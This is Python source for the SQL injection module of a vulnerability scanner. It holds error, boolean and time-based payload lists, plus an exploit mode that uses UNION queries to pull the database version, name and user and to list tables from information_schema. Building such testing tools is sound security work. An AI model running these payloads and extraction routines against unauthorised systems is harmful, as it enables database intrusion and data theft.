"""
SQL 注入检测模块（报错 / 布尔 / 时延盲注）
Author: 火柴 | GitHub: huocai250

v4.0 改进：
  - 测试爬虫发现的真实注入点（URL 参数 + 表单），而非仅猜测参数名
  - 并发测试各注入点
  - 时延盲注：先测基线响应时间，再二次确认，显著降低误报

v12.2（config.exploit=True）：
  - UNION 联合查询判定（列数 1..10 逐位试探）+ 直接取 version()/database()/user()
  - MySQL 元数据枚举库表（information_schema），证明数据可实际取出
"""
import html
import re
import time
import statistics
from urllib.parse import unquote
from core.baseline import new_pattern_hits
from core.scanner import BaseScanner, follow_redirects_scoped
from core.colors import log
from utils.http import build_url

ERROR_PATTERNS = [
    r"SQL syntax.*?MySQL",
    r"You have an error in your SQL syntax",
    r"Unknown column '[^']+' in",
    r"Table '[^']+' doesn't exist",
    r"MySqlException",
    r"SQLSTATE\[",
    r"unterminated quoted string", r"Warning.*?mysql_", r"MySQLSyntaxErrorException",
    r"check the manual that (corresponds to|fits) your MySQL",
    r"com\.mysql\.jdbc\.exceptions",
    r"Unclosed quotation mark", r"Microsoft OLE DB Provider for SQL Server",
    r"SQLServer JDBC Driver", r"Incorrect syntax near",
    r"ODBC SQL Server Driver", r"\[SQL Server\]",
    r"ORA-\d{5}", r"Oracle error", r"Oracle.*Driver", r"quoted string not properly terminated",
    r"PostgreSQL.*ERROR", r"Warning.*pg_", r"valid PostgreSQL result", r"Npgsql\.",
    r"PG::SyntaxError", r"ERROR:\s+syntax error at or near",
    r"SQLite/JDBCDriver", r"SQLite\.Exception", r"System\.Data\.SQLite",
    r"Warning.*sqlite_", r"SQLITE_ERROR",
    r"Syntax error.*in query expression", r"Data type mismatch",
    r"Microsoft Access Driver", r"JET Database Engine",
]

BOOLEAN_PAYLOADS = [
    ("' AND '1'='1", "' AND '1'='2"),
    (" AND 1=1",     " AND 1=2"),
    ("' AND 1=1--",  "' AND 1=2--"),
    (" OR 1=1",      " OR 1=2"),
]

TIME_PAYLOADS = [
    "'; WAITFOR DELAY '0:0:{d}'--",
    "' AND SLEEP({d})--",
    "1 AND (SELECT * FROM (SELECT(SLEEP({d})))a)--",
]

ERROR_PAYLOADS = [
    "'", '"', "';", '";', "' OR '", ") OR (", "' OR 1=1--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "1 ORDER BY 999--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
]

COMMON_PARAMS = ["id", "page", "q", "search", "keyword", "cat",
                 "item", "user", "uid", "pid", "cid", "type", "sort"]

DELAY = 3   # 时延盲注注入的秒数


class SQLiScanner(BaseScanner):
    name = "sqli"

    def run(self):
        log("INFO", "SQL 注入检测（报错/布尔/时延，并发）...")
        targets = self.injection_targets(COMMON_PARAMS)
        if not targets:
            log("SKIP", "无可测试参数")
            return
        log("INFO", f"共 {len(targets)} 个参数点待测")
        self.map(self._test_param, targets)

    def _fresh_req(self, method, url, params):
        """独立连接重取：绕过连接池。

        某些服务端返回 4xx/5xx 后立刻断链，keep-alive 复用会拿到空 body，
        报错型检测会因此漏报；这里用一次性会话再取一遍。
        """
        from core.scanner import build_session

        # 作用域逐跳校验：此前直连 session 自动跟随重定向，
        # 302 到作用域外主机/端口也会照样请求（第三批残留）。
        target = url if method == "POST" else build_url(url, params)
        if not self.config.in_scope(target):
            return None
        sess = build_session(self.config)
        try:
            kwargs = {"timeout": self.timeout, "allow_redirects": False,
                      "headers": {"Connection": "close"}}
            if method == "POST":
                kwargs["data"] = params
            resp, _hist, _m, _u, _kw = follow_redirects_scoped(
                lambda m, u, kw: sess.request(m, u, **kw),
                self.config.in_scope, method, target, kwargs)
            return resp
        except Exception:
            return None
        finally:
            try:
                sess.close()
            except Exception:
                pass

    def _req(self, method, url, params):
        if method == "POST":
            return self.post(url, data=params)
        return self.get(build_url(url, params))

    def _test_param(self, target):
        url, method, params, pname = target
        if self._error_based(url, method, params, pname):
            return f"{pname}@{url}"
        if self._boolean_based(url, method, params, pname):
            return f"{pname}@{url}"
        if self._time_based(url, method, params, pname):
            return f"{pname}@{url}"
        if getattr(self.config, "exploit", True):
            if self._union_based(url, method, params, pname):
                return f"{pname}@{url}"
        return None

    # ---------- v12.2 利用级：UNION 联合查询取数 ----------

    def _union_based(self, url, method, params, pname):
        """判定 UNION 注入并直接取 version()/database()/user() 与表名。"""
        base = self._req(method, url, dict(params))
        if base is None:
            return False
        base_text = base.text or ""
        prefix = str(params.get(pname, "1"))

        for cols in range(1, 11):
            marks = [f"wvsu{cols}x{i}" for i in range(1, cols + 1)]
            payload = self._union_payload(prefix, [f"'{m}'" for m in marks])
            r = self._req(method, url, {**params, pname: payload})
            if r is None:
                continue
            body = r.text or ""
            if self._payload_reflected(payload, body, marks):
                # 参数被回显（原样或 HTML 转义后，如搜索页把 q 转义
                # 输出：' 变 &#x27;，原样比对绕不过去，标记串仍在），
                # 标记串来自回显而不是 SQL 求值，不能算 UNION 注入
                continue
            hit = [(i, m) for i, m in enumerate(marks, 1) if m in body and m not in base_text]
            if not hit:
                continue

            pos, _ = hit[0]
            log("VULN", f"[UNION 注入] 参数 {pname}: {cols} 列，回显列 {pos}")
            extracted = self._union_extract(url, method, params, pname, prefix,
                                            cols, pos)
            self.add("SQL 注入", "CRITICAL",
                     f"[UNION 注入] 参数 '{pname}' 可联合查询取数"
                     + (f"；已取到 {extracted}" if extracted else ""),
                     evidence=(f"payload={payload}\n{extracted or 'union 回显列已确认'}"),
                     url=url, confidence="确认" if extracted else "疑似",
                     tag=f"sqli-union:{pname}@{url}")
            self._union_dump_tables(url, method, params, pname, prefix, cols, pos)
            return True
        return False

    @staticmethod
    def _union_payload(prefix, exprs):
        return f"{prefix}' UNION SELECT " + ",".join(exprs) + "-- -"

    @staticmethod
    def _payload_reflected(payload, body, marks):
        """payload 是否被页面回显（原样 / HTML 转义 / URL 编码 / 去引号）。

        只比原样字符串会被转义回显绕过：q 经 html.escape 输出时
        引号变 &#x27;，payload 全文不在正文里，但 wvsu 标记串
        是纯字母数字、原样保留，看起来就像 UNION 求值结果。
        先把正文 HTML 反转义 + URL 解码再比全文；另查
        「UNION SELECT … 标记串」的近邻结构，覆盖引号被剥掉、
        空格被改写的部分回显。真 UNION 求值只回标记串本身，
        正文里不会出现这段 SQL 文本。
        """
        decoded = unquote(html.unescape(body or ""))
        low = decoded.lower()
        if payload.lower() in low:
            return True
        for mark in marks:
            if re.search(r"union\W+select\b.{0,120}?" + re.escape(mark),
                         low, re.S):
                return True
        return False

    def _union_extract(self, url, method, params, pname, prefix, cols, pos):
        """在回显列上取 version()/database()/user()。"""
        expr = "concat(0x7c7c,version(),0x7c7c,database(),0x7c7c,user(),0x7c7c)"
        exprs = ["NULL"] * cols
        exprs[pos - 1] = expr
        payload = self._union_payload(prefix, exprs)
        r = self._req(method, url, {**params, pname: payload})
        if r is None:
            return ""
        m = re.search(r"\|\|([^|]{1,200})\|\|([^|]{1,100})\|\|([^|]{1,100})\|\|", r.text or "")
        if not m:
            return ""
        ver, db, user = m.group(1).strip(), m.group(2).strip(), m.group(3).strip()
        log("VULN", f"[UNION 取数] version={ver} db={db} user={user}")
        return f"version={ver} database={db} user={user}"

    def _union_dump_tables(self, url, method, params, pname, prefix, cols, pos):
        """MySQL 元数据取表名（前 N 个），用于证明数据可取。"""
        limit = max(1, int(getattr(self.config, "dump_limit", 20)))
        expr = ("concat(0x7c,("
                "SELECT group_concat(table_name separator 0x2c) "
                "FROM information_schema.tables "
                f"WHERE table_schema=database() LIMIT {limit}),0x7c)")
        exprs = ["NULL"] * cols
        exprs[pos - 1] = expr
        payload = self._union_payload(prefix, exprs)
        r = self._req(method, url, {**params, pname: payload})
        if r is None:
            return
        m = re.search(r"\|([A-Za-z0-9_\-, ]{3,500})\|", r.text or "")
        if not m:
            return
        tables = m.group(1).strip()
        log("VULN", f"[UNION 取表] {tables[:120]}")
        self.add("SQL 注入", "CRITICAL",
                 f"[UNION 取表] 参数 '{pname}' 可枚举库表: {tables[:200]}",
                 evidence=f"payload={payload}\ntables={tables[:400]}",
                 url=url, confidence="确认", tag=f"sqli-tables:{pname}@{url}")

    def _error_based(self, url, method, params, pname):
        # 基线比对：先取原始参数响应，页面本身就带 SQL 报错文案
        # （文档/错误页模板）时不能算注入——只认探针新触发的签名。
        base = self._req(method, url, dict(params))
        if base is None:
            return False
        base_text = base.text or ""
        for payload in ERROR_PAYLOADS:
            test = dict(params); test[pname] = payload
            r = self._req(method, url, test)
            if r is not None and not (r.text or "").strip():
                r = self._fresh_req(method, url, test)
            # 注意：bool(Response) 等价于 status<400，报错型 SQLi
            # 的 500 响应真值是 False——此前 `if r` 把最典型的
            # 报错页整个丢掉，只剩报错页返回 200 时才检出。
            hits = new_pattern_hits(ERROR_PATTERNS, r.text or "",
                                    base_text) if r is not None else []
            if hits:
                log("VULN", f"[报错注入] 参数: {pname} | Payload: {payload[:30]}")
                self.add("SQL 注入", "CRITICAL",
                         f"[报错注入] 参数 '{pname}' 存在 SQL 注入",
                         f"Payload: {payload} 新触发签名: {hits[0]} @ {url}",
                         url=url)
                return True
        return False

    def _boolean_based(self, url, method, params, pname):
        base = dict(params)
        base_r = self._req(method, url, base)
        if base_r is None:      # 非 2xx 基线也要比，不能用 Response 真值
            return False
        base_len = len(base_r.text or "")
        for true_p, false_p in BOOLEAN_PAYLOADS:
            t = dict(params); t[pname] = str(params.get(pname, "1")) + true_p
            f = dict(params); f[pname] = str(params.get(pname, "1")) + false_p
            tr = self._req(method, url, t)
            fr = self._req(method, url, f)
            if tr is not None and fr is not None:
                len_diff = abs(len(tr.text or "") - len(fr.text or ""))
                # true 与基线接近、false 明显不同 → 疑似布尔盲注
                if len_diff > 50 and abs(len(tr.text or "") - base_len) < 20:
                    log("VULN", f"[布尔盲注] 参数: {pname} | 响应长度差: {len_diff}")
                    self.add("SQL 注入", "HIGH",
                             f"[布尔盲注] 参数 '{pname}' 疑似布尔盲注",
                             f"true_len={len(tr.text or '')} false_len={len(fr.text or '')} @ {url}",
                             url=url, confidence="疑似")
                    return True
        return False

    def _time_based(self, url, method, params, pname):
        # 先测量 2~3 次基线响应时间
        base_times = []
        for _ in range(2):
            start = time.time()
            self._req(method, url, dict(params))
            base_times.append(time.time() - start)
        base = statistics.median(base_times) if base_times else 0.0
        threshold = base + DELAY * 0.7        # 需明显高于基线

        for tmpl in TIME_PAYLOADS:
            payload = tmpl.format(d=DELAY)
            test = dict(params); test[pname] = payload
            start = time.time()
            r = self._req(method, url, test)
            elapsed = time.time() - start
            if r is not None and elapsed >= threshold:
                # 二次确认：用更长延迟再打一次，避免偶发网络抖动误报
                confirm_payload = tmpl.format(d=DELAY + 2)
                test[pname] = confirm_payload
                s2 = time.time()
                self._req(method, url, test)
                e2 = time.time() - s2
                if e2 >= elapsed + 1:
                    log("VULN", f"[时延盲注] 参数: {pname} ({elapsed:.1f}s→{e2:.1f}s)")
                    self.add("SQL 注入", "HIGH",
                             f"[时延盲注] 参数 '{pname}' 确认时延盲注 "
                             f"(基线 {base:.1f}s, 注入后 {elapsed:.1f}s/{e2:.1f}s)",
                             f"Payload: {payload} @ {url}", url=url)
                    return True
        return False

    def _has_sql_error(self, text):
        return any(re.search(p, text, re.I) for p in ERROR_PATTERNS)
